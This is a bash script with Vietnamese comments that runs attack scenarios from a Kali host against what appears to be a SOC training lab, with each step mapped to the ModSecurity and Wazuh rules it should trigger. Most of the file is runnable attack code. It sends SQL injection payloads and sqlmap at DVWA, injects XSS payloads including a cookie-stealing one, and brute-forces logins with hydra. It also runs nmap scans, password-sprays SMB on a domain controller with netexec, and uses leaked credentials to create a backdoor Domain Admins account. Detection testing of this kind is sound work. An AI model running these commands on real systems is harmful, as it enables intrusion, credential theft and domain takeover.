#!/usr/bin/env bash
# scenarios.sh — kịch bản tấn công chạy TRÊN kali01 (chế độ nhanh). Không cần root. In mốc UTC + kết quả ngắn.
#   bash scenarios.sh s1|s2|s4|s5|s6|s7|s8 [đích]
# S1 SQLi vào DVWA qua WAF (curl + sqlmap giới hạn)      → ModSecurity 942xxx → Wazuh 100101/100110
# S2 XSS phản xạ + lưu trữ                               → ModSecurity 941xxx → Wazuh 100103
# S4 brute force form đăng nhập DVWA (hydra)             → nhiều POST /login.php → Wazuh 100120
# S5 quét cổng (nmap) web01 + fw01                        → fw01 block nhiều cổng → Wazuh 100201
# S6 truy cập trái phép WAN → dc01/wazuh01/SOC           → fw01 block → Wazuh 100202
# S7 brute force SMB/Kerberos dc01 (netexec)             → 4625 nhiều → Wazuh 100301
# S8 dùng thông tin lộ: tạo user + thêm Domain Admins     → 4720/4728 → Wazuh 100304
set -uo pipefail
S="${1:?s1|s2|s4|s5|s6|s7|s8}"; WEB="${WEB:-10.10.20.10}"; DC="${DC:-10.10.30.10}"
ts() { date -u +%FT%TZ; }
echo "### $S bắt đầu $(ts) từ $(hostname) $(ip -br addr show eth0 | awk '{print $3}')"
case "$S" in
  s1)
    for q in "1' OR '1'='1" "1' UNION SELECT user,password FROM users-- -" "1 AND 1=1-- -" "1' AND SLEEP(1)-- -"; do
      c="$(curl -s -m 10 -o /dev/null -w '%{http_code}' -G --data-urlencode "id=$q" --data-urlencode Submit=Submit "http://$WEB/vulnerabilities/sqli/")"
      echo "  curl sqli [$q] → HTTP $c"
    done
    command -v sqlmap >/dev/null && timeout 120 sqlmap -u "http://$WEB/vulnerabilities/sqli/?id=1&Submit=Submit" --batch --level 1 --risk 1 \
      --technique=B --threads 2 --flush-session --output-dir=/tmp/sqlmap-soc 2>/dev/null | grep -E 'WAF|403|not injectable|injectable' | head -5
    ;;
  s2)
    for p in "<script>alert(1)</script>" "<img src=x onerror=alert(document.cookie)>" "<svg/onload=alert('xss')>"; do
      c="$(curl -s -m 10 -o /dev/null -w '%{http_code}' -G --data-urlencode "name=$p" "http://$WEB/vulnerabilities/xss_r/")"
      echo "  XSS phản xạ [$p] → HTTP $c"
      c="$(curl -s -m 10 -o /dev/null -w '%{http_code}' --data-urlencode "txtName=soc" --data-urlencode "mtxMessage=$p" --data-urlencode "btnSign=Sign Guestbook" "http://$WEB/vulnerabilities/xss_s/")"
      echo "  XSS lưu trữ [$p] → HTTP $c"
    done
    ;;
  s4)
    printf '%s\n' admin root user test dvwa > /tmp/soc-users.txt
    printf '%s\n' 123456 password admin letmein qwerty abc123 dragon monkey iloveyou 111111 > /tmp/soc-pass.txt
    if command -v hydra >/dev/null; then
      timeout 120 hydra -L /tmp/soc-users.txt -P /tmp/soc-pass.txt -t 4 -I "$WEB" http-post-form \
        "/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" 2>&1 | grep -E 'attacking|host:|completed|valid' | head -5
    else
      for i in $(seq 1 30); do curl -s -m 5 -o /dev/null -d "username=admin&password=wrong$i&Login=Login" "http://$WEB/login.php"; done; echo "  30 POST /login.php sai mật khẩu (curl)"
    fi
    ;;
  s5)
    timeout 180 nmap -Pn -T4 -sS --top-ports 200 "$WEB" 10.10.10.254 2>/dev/null | grep -E '^Nmap scan|open|filtered|Host is up' | head -12 \
      || timeout 180 nmap -Pn -T4 -sT --top-ports 200 "$WEB" 10.10.10.254 | grep -E '^Nmap scan|open' | head -12
    ;;
  s6)
    for t in "$DC 445" "$DC 3389" "10.10.40.10 1514" "10.10.40.10 443" "10.10.40.254 443" "$DC 88"; do
      set -- $t; r="$(timeout 4 bash -c "echo > /dev/tcp/$1/$2" 2>/dev/null && echo OPEN || echo CHẶN)"; echo "  $1:$2 → $r"
    done
    ;;
  s7)
    U="${U:-/tmp/soc-users.txt}"; printf '%s\n' administrator alice bob carol svc_backup > /tmp/soc-users.txt
    printf '%s\n' Winter2026! Password1 Welcome1 Spring2026! Company123 > /tmp/soc-pass.txt
    if command -v netexec >/dev/null || command -v nxc >/dev/null; then
      NX="$(command -v netexec || command -v nxc)"
      timeout 180 "$NX" smb "$DC" -u /tmp/soc-users.txt -p /tmp/soc-pass.txt --continue-on-success 2>&1 | grep -E 'STATUS|\[\+\]|\[-\]' | head -12
    else echo "  không có netexec/nxc"; exit 1; fi
    ;;
  s8)
    : "${S8_USER:?cần S8_USER (user bị lộ)}" "${S8_PASS:?cần S8_PASS}" "${DOMAIN:=CORP}"
    NEWU="soc_bd$(date +%H%M%S)"; NP="Bd$(date +%s)!x9"
    # net rpc (Samba) — chỉ giao thức quản trị AD (SAMR), không thực thi lệnh trên DC
    timeout 60 net rpc user add "$NEWU" "$NP" -U "$DOMAIN/$S8_USER%$S8_PASS" -S "$DC" 2>&1 | tail -2
    timeout 60 net rpc group addmem "Domain Admins" "$NEWU" -U "$DOMAIN/$S8_USER%$S8_PASS" -S "$DC" 2>&1 | tail -2
    echo "  Domain Admins: $(timeout 60 net rpc group members "Domain Admins" -U "$DOMAIN/$S8_USER%$S8_PASS" -S "$DC" 2>/dev/null | tr '
' ' ')"
    echo "  user mới: $NEWU"
    ;;
  *) echo "kịch bản không hỗ trợ: $S"; exit 2 ;;
esac
echo "### $S kết thúc $(ts)"
